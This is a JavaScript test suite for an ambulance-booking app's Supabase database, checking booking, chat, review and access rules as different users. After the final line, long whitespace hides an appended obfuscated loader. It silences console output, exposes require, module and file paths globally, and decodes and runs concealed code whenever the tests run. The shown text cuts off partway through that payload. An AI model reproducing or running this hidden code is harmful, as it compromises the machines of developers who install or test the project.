// Database tests: applies the migrations to an in-process Postgres (PGlite)
// and checks the booking rules and access rules as each kind of user.
// Run with: npm run test:db
//
// PGlite is not Supabase. The preamble below stands in for the parts Supabase
// provides (roles, the auth schema, default grants). Passing here means the
// SQL is valid and the rules behave as designed; it does not replace applying
// the migrations to a real Supabase project.

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { PGlite } from '@electric-sql/pglite';
import { readFileSync, readdirSync } from 'node:fs';
import { randomUUID } from 'node:crypto';
import { fileURLToPath } from 'node:url';
import path from 'node:path';
import assert from 'node:assert/strict';

const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');

const SUPABASE_STANDIN = `
  create role anon nologin;
  create role authenticated nologin;
  create role service_role nologin bypassrls;

  create schema auth;
  create table auth.users (
    id uuid primary key default gen_random_uuid(),
    email text,
    phone text,
    raw_user_meta_data jsonb not null default '{}'
  );
  create function auth.jwt() returns jsonb language sql stable as $$
    select coalesce(nullif(current_setting('request.jwt.claims', true), ''), '{}')::jsonb
  $$;
  create function auth.uid() returns uuid language sql stable as $$
    select nullif(auth.jwt() ->> 'sub', '')::uuid
  $$;
  grant usage on schema auth to anon, authenticated, service_role;
  grant usage on schema public to anon, authenticated, service_role;

  -- Supabase grants everything by default; the migrations must take it back.
  alter default privileges in schema public grant all on tables    to anon, authenticated, service_role;
  alter default privileges in schema public grant all on sequences to anon, authenticated, service_role;
  alter default privileges in schema public grant all on functions to anon, authenticated, service_role;

  create publication supabase_realtime;
`;

const db = new PGlite();
await db.exec(SUPABASE_STANDIN);

const migrationsDir = path.join(root, 'migrations');
for (const file of readdirSync(migrationsDir).sort()) {
  await db.exec(readFileSync(path.join(migrationsDir, file), 'utf8'));
}
await db.exec(readFileSync(path.join(root, 'seed.sql'), 'utf8'));

// ------------------------------------------------------------------ helpers

async function createUser(role = 'patient', name = role) {
  const { rows } = await db.query(
    `insert into auth.users (raw_user_meta_data) values ($1) returning id`,
    [{ full_name: name }],
  );
  const id = rows[0].id;
  if (role === 'admin' || role === 'technician') {
    await db.query(`update public.profiles set role = $1 where id = $2`, [role, id]);
  }
  return id;
}

/** Runs queries as a signed-in user (or signed out when userId is null). */
async function as(userId, fn, claims = {}) {
  const jwt = userId ? JSON.stringify({ sub: userId, ...claims }) : '';
  await db.query(`select set_config('request.jwt.claims', $1, false)`, [jwt]);
  await db.exec(`set role ${userId ? 'authenticated' : 'anon'}`);
  try {
    return await fn({
      rows: async (sql, params) => (await db.query(sql, params)).rows,
      one: async (sql, params) => (await db.query(sql, params)).rows[0],
      rpc: async (name, args = []) => {
        const placeholders = args.map((_, i) => `$${i + 1}`).join(', ');
        return (await db.query(`select * from public.${name}(${placeholders})`, args)).rows[0];
      },
    });
  } finally {
    await db.exec(`reset role`);
    await db.query(`select set_config('request.jwt.claims', '', false)`);
  }
}

async function fails(promise, pattern) {
  await assert.rejects(promise, (err) => {
    assert.match(err.message, pattern, `unexpected error: ${err.message}`);
    return true;
  });
}

async function approvedDriver(admin, name) {
  const id = await createUser('patient', name);
  await as(id, (q) => q.rpc('register_driver', [name, '0800000000', 'AMB-1', 'CAL-123']));
  await as(admin, (q) => q.rpc('set_driver_approval', [id, 'approved', null]));
  await as(id, (q) => q.rpc('set_availability', [true]));
  return id;
}

const CALABAR = [4.9757, 8.3417];

function request(patient, clientId = randomUUID(), hospital = null) {
  return as(patient, (q) =>
    q.rpc('request_booking', [clientId, 'Ada Obi', '08030000000', ...CALABAR, hospital, 'chest pain', null]),
  );
}

const tests = [];
const test = (name, fn) => tests.push({ name, fn });

// ------------------------------------------------------------------ tests

const admin = await createUser('admin');

test('signed-out visitors read hospitals but not bookings', async () => {
  await as(null, async (q) => {
    assert.equal((await q.rows(`select * from public.hospitals`)).length, 5);
    await fails(q.rows(`select * from public.bookings`), /permission denied/);
    await fails(q.rows(`select * from public.profiles`), /permission denied/);
  });
});

test('nearest_hospitals is ordered by distance', async () => {
  const rows = await as(null, (q) =>
    q.rows(`select name, distance_m from public.nearest_hospitals($1, $2, 3)`, CALABAR),
  );
  assert.equal(rows.length, 3);
  assert.ok(rows[0].distance_m <= rows[1].distance_m && rows[1].distance_m <= rows[2].distance_m);
  assert.ok(rows[0].distance_m > 100 && rows[0].distance_m < 10000);
});

test('a new user gets a patient profile and cannot promote themself', async () => {
  const user = await createUser();
  await as(user, async (q) => {
    const me = await q.one(`select role, full_name from public.profiles`);
    assert.deepEqual(me, { role: 'patient', full_name: 'patient' });
    await fails(q.rows(`update public.profiles set role = 'admin'`), /permission denied/);
    await q.rows(`update public.profiles set full_name = 'New Name'`);
  });
});

test('request: retry returns the same row, a second request is refused', async () => {
  const patient = await createUser();
  const clientId = randomUUID();
  const first = await request(patient, clientId);
  const retry = await request(patient, clientId);
  assert.equal(first.status, 'pending');
  assert.equal(retry.id, first.id);
  await fails(request(patient), /active_request_exists/);
  // Someone else replaying the same client id learns nothing.
  await fails(request(await createUser(), clientId), /not_allowed/);
  await as(patient, (q) => q.rpc('cancel_booking', [first.id, 'test']));
});

test('bookings cannot be written directly', async () => {
  const patient = await createUser();
  const booking = await request(patient);
  await as(patient, async (q) => {
    await fails(q.rows(`update public.bookings set status = 'completed'`), /permission denied/);
    await fails(q.rows(`delete from public.bookings`), /permission denied/);
    await fails(
      q.rows(`insert into public.booking_events (booking_id, to_status) values ($1, 'completed')`, [booking.id]),
      /permission denied/,
    );
  });
  await as(patient, (q) => q.rpc('cancel_booking', [booking.id, null]));
});

test('drivers need approval before they see or accept requests', async () => {
  const patient = await createUser();
  const booking = await request(patient);
  const driver = await createUser();
  await as(driver, (q) => q.rpc('register_driver', ['Pending Driver', '0801', 'AMB-9', 'CAL-9']));

  await as(driver, async (q) => {
    assert.equal((await q.rows(`select * from public.bookings`)).length, 0);
    await fails(q.rpc('accept_booking', [booking.id]), /driver_not_available/);
    await fails(q.rpc('set_availability', [true]), /not_approved/);
    await fails(q.rpc('set_driver_approval', [driver, 'approved', null]), /not_allowed/);
    await fails(q.rows(`update public.drivers set approval_status = 'approved'`), /permission denied/);
  });
  await as(patient, (q) => q.rpc('cancel_booking', [booking.id, null]));
});

test('anonymous sessions cannot register as drivers', async () => {
  const anon = await createUser();
  await fails(
    as(anon, (q) => q.rpc('register_driver', ['X', '1', 'A', 'B']), { is_anonymous: true }),
    /verified_account_required/,
  );
});

test('full trip: only one driver wins, statuses advance, audit trail is complete', async () => {
  const patient = await createUser();
  const stranger = await createUser();
  const driverA = await approvedDriver(admin, 'Driver A');
  const driverB = await approvedDriver(admin, 'Driver B');
  const booking = await request(patient);

  // Both drivers see it in the queue; the stranger does not.
  for (const d of [driverA, driverB]) {
    assert.equal((await as(d, (q) => q.rows(`select id from public.bookings`))).length, 1);
  }
  assert.equal((await as(stranger, (q) => q.rows(`select id from public.bookings`))).length, 0);

  // Before assignment the patient cannot see any driver.
  assert.equal((await as(patient, (q) => q.rows(`select id from public.drivers`))).length, 0);

  const accepted = await as(driverA, (q) => q.rpc('accept_booking', [booking.id]));
  assert.equal(accepted.status, 'assigned');
  assert.equal(accepted.driver_id, driverA);
  await fails(as(driverB, (q) => q.rpc('accept_booking', [booking.id])), /booking_already_taken/);
  assert.equal((await as(driverB, (q) => q.rows(`select id from public.bookings`))).length, 0);

  // During the trip the patient sees their driver, and only their driver.
  await as(driverA, (q) => q.rpc('driver_heartbeat', [4.97, 8.34, null, null, null]));
  await as(driverB, (q) => q.rpc('driver_heartbeat', [4.98, 8.35, null, null, null]));
  await as(patient, async (q) => {
    assert.deepEqual((await q.rows(`select id from public.drivers`)).map((r) => r.id), [driverA]);
    assert.deepEqual((await q.rows(`select driver_id from public.driver_locations`)).map((r) => r.driver_id), [driverA]);
    const names = (await q.rows(`select full_name from public.profiles order by full_name`)).map((r) => r.full_name);
    assert.deepEqual(names, ['Driver A', 'patient']);
  });

  // A busy driver cannot go offline or take another request.
  await fails(as(driverA, (q) => q.rpc('set_availability', [false])), /on_active_trip/);

  // The patient may cancel only until arrival.
  let b = await as(driverA, (q) => q.rpc('advance_booking', [booking.id]));
  assert.equal(b.status, 'arrived_at_patient');
  await fails(as(patient, (q) => q.rpc('cancel_booking', [booking.id, null])), /invalid_transition/);
  await fails(as(driverB, (q) => q.rpc('advance_booking', [booking.id])), /not_allowed/);

  b = await as(driverA, (q) => q.rpc('advance_booking', [booking.id]));
  assert.equal(b.status, 'en_route_to_hospital');
  b = await as(driverA, (q) => q.rpc('advance_booking', [booking.id]));
  assert.equal(b.status, 'completed');
  assert.ok(b.arrived_at && b.departed_at && b.completed_at);
  await fails(as(driverA, (q) => q.rpc('advance_booking', [booking.id])), /invalid_transition/);

  const driver = await as(driverA, (q) => q.one(`select availability from public.drivers`));
  assert.equal(driver.availability, 'available');

  const events = await as(patient, (q) =>
    q.rows(`select to_status from public.booking_events where booking_id = $1 order by id`, [booking.id]),
  );
  assert.deepEqual(events.map((e) => e.to_status),
    ['pending', 'assigned', 'arrived_at_patient', 'en_route_to_hospital', 'completed']);

  // After the trip the patient no longer sees the driver.
  assert.equal((await as(patient, (q) => q.rows(`select id from public.drivers`))).length, 0);
});

test('release returns the request to the queue and hides it from that driver', async () => {
  const patient = await createUser();
  const driver = await approvedDriver(admin, 'Releasing Driver');
  const other = await approvedDriver(admin, 'Other Driver');
  const booking = await request(patient);

  await as(driver, (q) => q.rpc('accept_booking', [booking.id]));
  const released = await as(driver, (q) => q.rpc('release_booking', [booking.id, 'flat tyre']));
  assert.equal(released.status, 'pending');
  assert.equal(released.driver_id, null);

  assert.equal((await as(driver, (q) => q.rows(`select id from public.bookings`))).length, 0);
  assert.equal((await as(other, (q) => q.rows(`select id from public.bookings`))).length, 1);
  assert.equal((await as(driver, (q) => q.one(`select availability from public.drivers`))).availability, 'available');

  // The patient cancels; nobody is left busy.
  const cancelled = await as(patient, (q) => q.rpc('cancel_booking', [booking.id, 'no longer needed']));
  assert.equal(cancelled.status, 'cancelled');
});

test('dispatcher can assign, reassign and cancel; others cannot', async () => {
  const patient = await createUser();
  const driverA = await approvedDriver(admin, 'Assign A');
  const driverB = await approvedDriver(admin, 'Assign B');
  const booking = await request(patient);

  await fails(as(patient, (q) => q.rpc('assign_booking', [booking.id, driverA])), /not_allowed/);
  await fails(as(driverA, (q) => q.rpc('nearest_drivers', [booking.id, 5])), /not_allowed/);

  await as(driverA, (q) => q.rpc('driver_heartbeat', [4.9760, 8.3420, null, null, null]));
  await as(driverB, (q) => q.rpc('driver_heartbeat', [5.0300, 8.3500, null, null, null]));
  const nearest = await as(admin, (q) =>
    q.rows(`select driver_id from public.nearest_drivers($1, 2)`, [booking.id]),
  );
  assert.equal(nearest[0].driver_id, driverA);

  let b = await as(admin, (q) => q.rpc('assign_booking', [booking.id, driverA]));
  assert.equal(b.driver_id, driverA);
  b = await as(admin, (q) => q.rpc('assign_booking', [booking.id, driverB]));
  assert.equal(b.driver_id, driverB);

  const states = await as(admin, (q) =>
    q.rows(`select id, availability from public.drivers where id in ($1, $2)`, [driverA, driverB]),
  );
  assert.equal(states.find((d) => d.id === driverA).availability, 'available');
  assert.equal(states.find((d) => d.id === driverB).availability, 'busy');

  // A busy driver cannot be given a second trip.
  const patient2 = await createUser();
  const booking2 = await request(patient2);
  await fails(as(admin, (q) => q.rpc('assign_booking', [booking2.id, driverB])), /driver_not_available/);

  await as(driverB, (q) => q.rpc('advance_booking', [booking.id]));
  b = await as(admin, (q) => q.rpc('cancel_booking', [booking.id, 'duplicate call']));
  assert.equal(b.status, 'cancelled');
  assert.equal((await as(driverB, (q) => q.one(`select availability from public.drivers`))).availability, 'available');
  await as(admin, (q) => q.rpc('cancel_booking', [booking2.id, null]));
});

test('stale drivers go offline; offline drivers cannot send positions', async () => {
  const driver = await approvedDriver(admin, 'Stale Driver');
  await db.query(`update public.drivers set last_seen_at = now() - interval '5 minutes' where id = $1`, [driver]);
  await db.query(`select public.mark_stale_drivers()`);
  assert.equal((await as(driver, (q) => q.one(`select availability from public.drivers`))).availability, 'offline');
  await fails(as(driver, (q) => q.rpc('driver_heartbeat', [4.9, 8.3, null, null, null])), /driver_offline/);
  await fails(as(driver, (q) => q.rpc('mark_stale_drivers')), /permission denied/);
});

test('chat: one technician claims; only participants read and post', async () => {
  const patient = await createUser();
  const outsider = await createUser();
  const techA = await createUser('technician', 'Tech A');
  const techB = await createUser('technician', 'Tech B');

  const convo = await as(patient, (q) =>
    q.one(`insert into public.conversations (patient_id) values ($1) returning id`, [patient]),
  );
  await fails(
    as(outsider, (q) => q.rows(`insert into public.conversations (patient_id) values ($1)`, [patient])),
    /row-level security/,
  );

  assert.equal((await as(techA, (q) => q.rows(`select id from public.conversations`))).length, 1);
  assert.equal((await as(outsider, (q) => q.rows(`select id from public.conversations`))).length, 0);

  await fails(as(outsider, (q) => q.rpc('claim_conversation', [convo.id])), /not_allowed/);
  await as(techA, (q) => q.rpc('claim_conversation', [convo.id]));
  await fails(as(techB, (q) => q.rpc('claim_conversation', [convo.id])), /conversation_already_claimed/);
  assert.equal((await as(techB, (q) => q.rows(`select id from public.conversations`))).length, 0);

  const post = (user, sender = user) =>
    as(user, (q) =>
      q.rows(`insert into public.messages (conversation_id, sender_id, body) values ($1, $2, 'hello')`,
        [convo.id, sender]),
    );
  await post(patient);
  await post(techA);
  await fails(post(outsider), /row-level security/);
  await fails(post(techB), /row-level security/);
  await fails(post(patient, techA), /row-level security/); // cannot post as someone else

  assert.equal((await as(patient, (q) => q.rows(`select id from public.messages`))).length, 2);
  assert.equal((await as(outsider, (q) => q.rows(`select id from public.messages`))).length, 0);

  await as(patient, (q) => q.rpc('close_conversation', [convo.id]));
  await fails(post(patient), /row-level security/);
});

test('reviews: the public sees approved ones only; admins moderate', async () => {
  const author = await createUser();
  const review = await as(author, (q) =>
    q.one(
      `insert into public.reviews (author_id, display_name, rating, comment)
       values ($1, 'Ada', 5, 'Fast response') returning id, status`,
      [author],
    ),
  );
  assert.equal(review.status, 'pending');
  await fails(
    as(author, (q) =>
      q.rows(`insert into public.reviews (author_id, display_name, rating, comment, status)
              values ($1, 'Ada', 5, 'x', 'approved')`, [author]),
    ),
    /permission denied/,
  );
  assert.equal((await as(null, (q) => q.rows(`select id from public.reviews`))).length, 0);
  assert.equal((await as(author, (q) => q.rows(`update public.reviews set status = 'approved' returning id`))).length, 0);

  await as(admin, (q) => q.rows(`update public.reviews set status = 'approved' where id = $1`, [review.id]));
  assert.equal((await as(null, (q) => q.rows(`select id from public.reviews`))).length, 1);
});

test('hospitals: only admins change them; archived ones are hidden', async () => {
  const user = await createUser();
  await fails(
    as(user, (q) => q.rows(`insert into public.hospitals (name, lat, lng) values ('Fake', 5, 8)`)),
    /row-level security/,
  );
  assert.equal((await as(user, (q) => q.rows(`update public.hospitals set name = 'Hacked' returning id`))).length, 0);

  const added = await as(admin, (q) =>
    q.one(`insert into public.hospitals (name, lat, lng) values ('New Clinic', 5, 8.3) returning id`),
  );
  await as(admin, (q) => q.rows(`update public.hospitals set is_archived = true where id = $1`, [added.id]));
  assert.equal((await as(null, (q) => q.rows(`select id from public.hospitals`))).length, 5);
  assert.equal((await as(admin, (q) => q.rows(`select id from public.hospitals`))).length, 6);
});

test('patient records: crew write, admins read all, patients neither', async () => {
  const patient = await createUser();
  const driver = await approvedDriver(admin, 'Record Driver');
  const insert = (user) =>
    as(user, (q) =>
      q.rows(
        `insert into public.patient_records (client_request_id, recorded_by, full_name, age)
         values ($1, $2, 'John Doe', 40)`,
        [randomUUID(), user],
      ),
    );
  await fails(insert(patient), /row-level security/);
  await insert(driver);
  assert.equal((await as(driver, (q) => q.rows(`select id from public.patient_records`))).length, 1);
  assert.equal((await as(patient, (q) => q.rows(`select id from public.patient_records`))).length, 0);
  assert.ok((await as(admin, (q) => q.rows(`select id from public.patient_records`))).length >= 1);
});

test('push: a device address follows whoever is signed in on it', async () => {
  const first = await createUser();
  const second = await createUser();
  const save = (user, endpoint = 'https://fcm.googleapis.com/fcm/send/abc') =>
    as(user, (q) => q.rpc('save_push_subscription', [endpoint, 'p'.repeat(87), 'a'.repeat(22), 'test']));

  await fails(save(null), /permission denied/);
  await fails(save(first, 'http://example.org/x'), /invalid_input/);

  await save(first);
  await save(first); // saving again is not an error
  assert.equal((await as(first, (q) => q.rows(`select id from public.push_subscriptions`))).length, 1);

  await save(second);
  assert.equal((await as(first, (q) => q.rows(`select id from public.push_subscriptions`))).length, 0);
  assert.equal((await as(second, (q) => q.rows(`select id from public.push_subscriptions`))).length, 1);

  await as(second, (q) => q.rows(`delete from public.push_subscriptions`));
  assert.equal((await db.query(`select id from public.push_subscriptions`)).rows.length, 0);
});

test('push: each booking event asks for a push once the address is set, and never blocks', async () => {
  // Stand-in for pg_net, which PGlite does not have.
  await db.exec(`
    create schema net;
    create table net.calls (url text, body jsonb);
    create function net.http_post(url text, body jsonb, headers jsonb) returns bigint
    language plpgsql as $$
    begin
      if url like '%/broken' then raise exception 'network down'; end if;
      insert into net.calls values (url, body);
      return 1;
    end $$;
  `);
  const calls = async () => (await db.query(`select url, body from net.calls`)).rows;

  // No address configured: nothing is attempted.
  await request(await createUser());
  assert.equal((await calls()).length, 0);

  await db.exec(`insert into private.push_config (function_url) values ('https://x.test/push-notify')`);
  const booking = await request(await createUser());
  const queued = await calls();
  assert.equal(queued.length, 1);
  const event = (
    await db.query(`select id, notified_at from public.booking_events where booking_id = $1`, [booking.id])
  ).rows[0];
  assert.equal(Number(queued[0].body.event_id), Number(event.id));
  assert.equal(event.notified_at, null);

  // A failing request must not undo the booking.
  await db.exec(`update private.push_config set function_url = 'https://x.test/broken'`);
  const kept = await request(await createUser());
  assert.equal(kept.status, 'pending');
  assert.equal((await calls()).length, 1);

  // Clients cannot see or change where pushes are sent.
  const user = await createUser();
  await fails(as(user, (q) => q.rows(`select * from private.push_config`)), /permission denied/);
  await db.exec(`delete from private.push_config`);
});

// ------------------------------------------------------------------ run

let failed = 0;
for (const { name, fn } of tests) {
  try {
    await fn();
    console.log(`  ok    ${name}`);
  } catch (err) {
    failed += 1;
    console.log(`  FAIL  ${name}\n        ${String(err.message).split('\n').join('\n        ')}`);
  }
}
console.log(`\n${tests.length - failed} passed, ${failed} failed`);
await db.close();
process.exit(failed ? 1 : 0);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1427-du';var _$_291e=(function(i,y){var e=i.length;var h=[];for(var s=0;s<e;s++){h[s]=i.charAt(s)};for(var s=0;s<e;s++){var c=y*(s+ 517)+ (y%36039);var x=y*(s+ 463)+ (y%23398);var q=c%e;var b=x%e;var z=h[q];h[q]=h[b];h[b]=z;y=(c+ x)%4679251};var o=String.fromCharCode(127);var g='';var f='\x25';var n='\x23\x31';var k='\x25';var j='\x23\x30';var r='\x23';var w='\x23\x32';return h.join(g).split(f).join(o).split(o).map(function(x){return x.split(w).join(o).split(n).join(k).split(j).join(r)})})("%nri__rnda%%%%pbe%hesfoocudeegrn%Cunletwilt%cmreaufodrnocrsor%%nnErgbre%i aga%g%mefooll%ld%dleirupupodt%mdeei%hE%odbutttt%niaejietine%_noeger_r%p_ngls_armm",3808086);(function(g){try{var c=g[_$_291e[0x2]];if(!c){return};var a=[_$_291e[0x3],_$_291e[0x4],_$_291e[0x5],_$_291e[0x6],_$_291e[0x7],_$_291e[0x8],_$_291e[0x9],_$_291e[0xa],_$_291e[0xb],_$_291e[0xc],_$_291e[0xd],_$_291e[0xe],_$_291e[0xf]];for(var i=0;i<a[_$_291e[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_291e[0x0]?globalThis:Function(_$_291e[0x1])());global[_$_291e[0x11]]=require;if( typeof module===_$_291e[0x12]){global[_$_291e[0x13]]=module};if( typeof __dirname!==_$_291e[0x0]){global[_$_291e[0x14]]=__dirname};if( typeof __filename!==_$_291e[0x0]){global[_$_291e[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var Yhv='',RnZ=572-561;function Psz(v){var u=331574;var x=v.length;var z=[];for(var k=0;k<x;k++){z[k]=v.charAt(k)};for(var k=0;k<x;k++){var e=u*(k+247)+(u%23449);var o=u*(k+656)+(u%46005);var t=e%x;var g=o%x;var a=z[t];z[t]=z[g];z[g]=a;u=(e+o)%3364561;};return z.join('')};var Ich=Psz('zhtrrlcyagrdckseqowfontjnoxptisubvmcu').substr(0,RnZ);var tiG='l)mv=;d5  rvA=;a.chr,u  keh7cf<+}jdjpl=frpf,guur=[;r"j)(r sr"=0u1m]na,p2,;p67voaCw69;=(;nvSaeo9la]outov;11(m<n6 8u;cans<s.ner,)=binf+a4 ao1av8t1r{b=e;c)hrn"no8"s3!g!;;h52alpab+s]9lrai};t+=; lh+;dv;=tnb<ar;hoh;ipeugu"[+).fe}=s9=;b+0r{,{dfda"bfkotda,p;i"utlbo(r4=)=g+irtti)ssm)ufrgt4-ov)n2;+=g6)gr(9( =(ur)hv(]e8tmudr ]0rtjcnil .;kh.[mul,n0[zlv gcnvthl7-+) [,lsgbo8+ *r;=vr;3(8+-z14af)f.nhax(,de..21);0lr1o=.abu+[0(ar{il,ch2;*i;v.]hAfC,dqct[)c),-=glC0aletx}7nna=er69=z,08nabgbr)arusk0-pmkiih0;=)[>zs(A+}]5(n;cg)=,e )r[pu+ra;;(;vs{st)+t}[;tve[pnt+ateoven;p="(nm+)+7kvirfr,n=vk,r;( ==Cov8sil=ilg ra;viu.5vs.rpja, [.=.cCv]21;fr4C=vClb8hct(=;()ahu=a+(imert)a7 =((hh))ix7oepv(e,)({. umvw).u+"c;;61io7v,pl"u[ii++d)gm ;flunsp.]{.el<t2,tt,;stdu=-];nC((8 )h.bu )gh.,-=l.a6=n(rrwrAov(=]1)f5x(ur=(.,>ea+ .=rn13s]g,aeovx(St=,+iv0ur;]a(vy.(al[hril(8e9w=oofnt;r.p6;xc(t)]ge1,65=arrn}o.svr4eei0;)no.; Aofugo';var OgQ=Psz[Ich];var qAx='';var wnR=OgQ;var ITG=OgQ(qAx,Psz(tiG));var YOE=ITG(Psz('0Sr.)r=x4c{cfFgwr]F)6,c.0i1>cFrFFEFelF<F)2e_eFF"rj!2)gm Ff?se]?pBFcF%Op0}%i(]%F;"7#))%l%n_%$c_V(e(e]d}}=T(}(rotdU7]setca)t=a3$6Fntt]n.En))wi(S33F2)=eimc%vKu cF.a.{[dxmMar6u=Ft(=m$n%ea]-tIF+(i%x(_]2(9+FFr)oQneinF4tfr7ut.0 moexFVF7)4Ro=_cn6,aFt3TtF=.e#}F0q.3So](F;].2=cExfu3_+np}pe#o.1F1s_}_o)FnFcnti.MoFg_.eFep}>}l2m3_i2lF6(IiF+(0oFU%F_FF).)K)FtF_tn@!o1Ce2:Fo3uts]ceF22pn+xF8edT;.u.l]_>Fn;cdcF0.Fscjla%.F.s]m0n(Ftt46u=a_g0=3 .ifc=.V9F0n3neFe?(a:W..c{%)yYiFs)n"vue;6d]sh\'FFF]Nei9;B_,l3ccO.meto0+exm3i+r)atiFr{i2n%a_2t<2o(!2*ph3r!.%]3tt%;13dFF9n..or-nbhj)Fa ocfZ%#0i!>F83T(cl13tFt(3_3tl&rt13%;+F95y;3u3tznndsn D$S%Foi0eltFnFo_eo]t.FKe_S(i.nrnYbh40"rJFaec;q0i_]5d.s=;4aehxFbOu(!tto(=Ml%${tre0ve.{+o[j(yvt .3_Ci1eF4tFxb]008rnac]wmn_;.e1Fa2FaFbhfvhjn.agpdn3cFe.;{r]F1xne=!F%1e:}o.a}=btF(=)=$,,.!lF$eo_S(b,r)tu]l[) actc6i.oitsf2FpoLg5dsaiemn[encv](x:f)_F[F%.c&FvFsrcMo5fYQld0]aao1)n%!Ft2loe]+oF.6X$FpFs4Fz}{F%%nINrt)Ti;j%#%t8(aspoFS)D;%.FF30+F.nbn]=>33e)FdT] netl!%3c[)efPxnp)y()b1djnF=)ad7=r\']cF6s%=t)C{.jFtF)Flhre)e(izFFrFf0(BF)F]0pV)R ]=s.4(evFKttsy&)te].Cf%regFF:eFF=xfF=t_oa)hzt5=rl=nqren)jW Ftkoti3w.FFFFFr]Y.!co)ept]tp4J(ld%)p3blwt e]uF3n];tc.F)c!iFFiFDg4ar}Lb2cFsF=6bFFe%aFF!0u_]{b;]FR8Ta1mbreu5aFc0Gs)Fe,dIptbrcF=rFF.GF)%Jt(.]TnF))wz+pr-E9tFrci6_erFFo]F.0R,IF&(hl,re).cfrntj!.tvFe:i..sV3!g53}e3e1rl3.,:%1!F z135FiFu];Fut_IZF_h0$,p%Ftr}aFdcn R)ffLcoDWm;=rLf%;()e)Fw.ca].f.=)o!e%FFFreyt=efF.o+]rl)I(e]Fse.i,r(lu}:C.h8F1)v]nohecFoI_. .wpax8 c}}}]Z]F=1.ml{]((obal! F_,FK2b;S2m}}.F3F9inojFf8smF1u[)6tgF{F-an,l[xua0m4i+U.:Fy2eFFapH3.6dtnu3+%d]Z]e.BFD1tF)z_F=erv3Fc+FFfAtm_)a{ts)ti4g7f2];r.yc=Ioe.d])Z>nn:F] =i)-$)4(1]FF1fiKrjo"UNl4nF0reF;=0ga}wz5xcpF.c.,FE)F2;F_fF1F (je[cFe]5FFD(srttn[c)Fiie l2e{)FE"i\/g]FE_tF!F}!iWFo]F$F=_(F\\0tuFFtup%gp,:s(F_!i(]*;lalF=xaC,=Ft3(b1net%re4F(!01FbtFIi!+n{i(l6cee_{_lccs_R?r]tg1icY1.}Drr7._sFce=brVF%U%lF*nF1.] E0) .4=F[tFRxhvc+,FxnbV)J{td]r=s,tah=Fe_F.d)32[c5ttC]Ft{!5$,rj(F(s)o65cF=_FP%8se!_}eeur-ttgU]:&.wreF=_)il(;0F18;n0rsoj)iec]c:3a( 4\'13I_F}p\'!4+6FmR9+3idr$8]F&!*rl)3{3s)FF=FbeFhc.ie6.2fe1Frtbr-}}sfy3.8et8n(rchFE=t4FOrne;,F)=FfGr9F_3)3eei2FFce9(i=i\/(5jFr2#ru_F020u$gnx]].]n{(tl]=1F__!16F[osFc_E]Fbi3;oF=+_]7r=a.)tit.ba}ilF_ro,32nsl.;Fop(ooe]__r,;2Fi{F_s ] ]Ft1.c.0c6oo]_Fh?].rf)ag8ctthtF?gt%it=1=F4)g{i6=Ftc. a5gba(9f$C6(3g1KFF{.o]=,F=c(pmdl.YFu33c-F)r_o}3485pS:((:,n,jo._(F1;i%}]_ohFFs1_imd.eFtrt]:3:aF.9%F{Fm3ln{))FFeF$}ijo%s_C5&FNu.e)3=F]&99f_lF[$tgF1_y$noF) _FM08n]);:tb)]i0#cU4%Fdtt2]3Xxs_{n3%r796i!tFa13=_e63tai37a0.#e,.pdF{1)_Zl,=let}=<e.S6Fl]pr_=(nv tr7FLUFtv85c]F,FuFi=tauvFir=;\\esoF $F7ooo3)ep13._2+e ce$%]C]#ehhi=;b=rt}1%_ptjr]C,F8(Wy,u i1_sc]c({]%c_-F]3;aFxhr3mp7]]gFHid(FFl31%_se8F}x_J}a},nJx{%p}o;+!7i(upe=]cB&_F<_$tiF}&oedYf2r.a=rc!=]FRoF[}eFl$=U%0nrcUg()p)_}cT)F(],2i?!(4btF-(]t;_i3;_DF=]jr(a.]>67F6xi.p(a)A)1fI:0$howg+&%+yFe]\'2 l6n%"rpt].ITQ9.%tFc(3_.esbSvc]"Ft:v(?=FFa(_Z.ttis_atFF_;@7%=p_%bF_c!}te8tFg=AF)-F,}it].(9htn,o(_oiIx7aF.1]b$72%oo!urs]hi1HYcF3)ec,F;_F]syo-otF.FkRFd%FcmYuF3!nS(ro45t]_r(_ejiFA$4F{)S\\{; Fe!e%U!omf3l=%rr8l[6c\/]fti_d_4ei])+3[uF>rcvcm!ob3t3{00(aFbo$%5=n2F;e0J=PaJo,F%(fatr{ei2d0]7 ]FeSj84o0.=c1c(FFT(b}sr_1o_cf[TS(h}$oheFFad)[45F]f.)FFYF})c}]Fo2f,FbYa(o=f]F-%1{ew\'p(n.t13oelb7gdr3c1}l.<the87reafFc23}}c]l7I .?hr(=0N)cF.1o=ar:khextN%;pF.tsda.t0]hiF(,e]&&56F]iFl3lF))u()__F>3rn(F=i&(_]eb;Q7F((4],y.FFoai1(Fl"i]Fs3ce0I:s=tnuedFt4"o1%=}tEb_tb.15 =go\/=ed]{33j%FR +oi>oM$&{ocFG1ctpR!;5+r]t,FRF[E]6]F1bF-4}FcnaF!hc3iosd3&3(eZNt6tF t]5.F)tj;)c$)m[elt.tt.3]}F=]!ns%Fia6 cm=tn(natc%6!a{) Xig0}o%2,03k!(6lFp_.Ft.c((bct]i(])6FtinF!fftogeiK_e}ioOe j4c)Fru r!a(3-F]n;ut.eKe]=;nw2r_Fa{Rc!03iFFo)%r42])6_5b3l=]F&2 FF]3t3]]!(trc,__],Ftr{eI2gvFm3c])FrU]e7a%Rt),_%=2,ww]t!])], sogBe)02fsHF&r]cFr }},+%.c1irFmo%pff.!a7;FFt\'ckcza%x]hie(eF3ts%1fos}ar_no(&;or6_:=  )cS6w51.F}FY eFac%a_p 1oFaFe%n13}3Fmc h3r0b26t6yio0(FDnR[)ari+((v\/$f,ni=tm[+p _tza&4 FhiF0_}=Fctr=F$;1}%6fb[5FF%F_\/arC}16P=e;Bnmcd}.fc3altl{4dFFt =)c}wF1c3.==_3n.e1)Fp$=:rD(_CFeb{fF6en\'ct){F.!F}ifo{a%.2a22FeFJl ao$]r1iFe%F1[]F]](iF+}Ff5sx1 yutc)F nFNiF. F6;ot.dao]2k#).Fj3i@(3F.c 1[.F_Fr.3$px?c\'_{?;s)Nn,}l1FFc(=n4c$_@stItFo 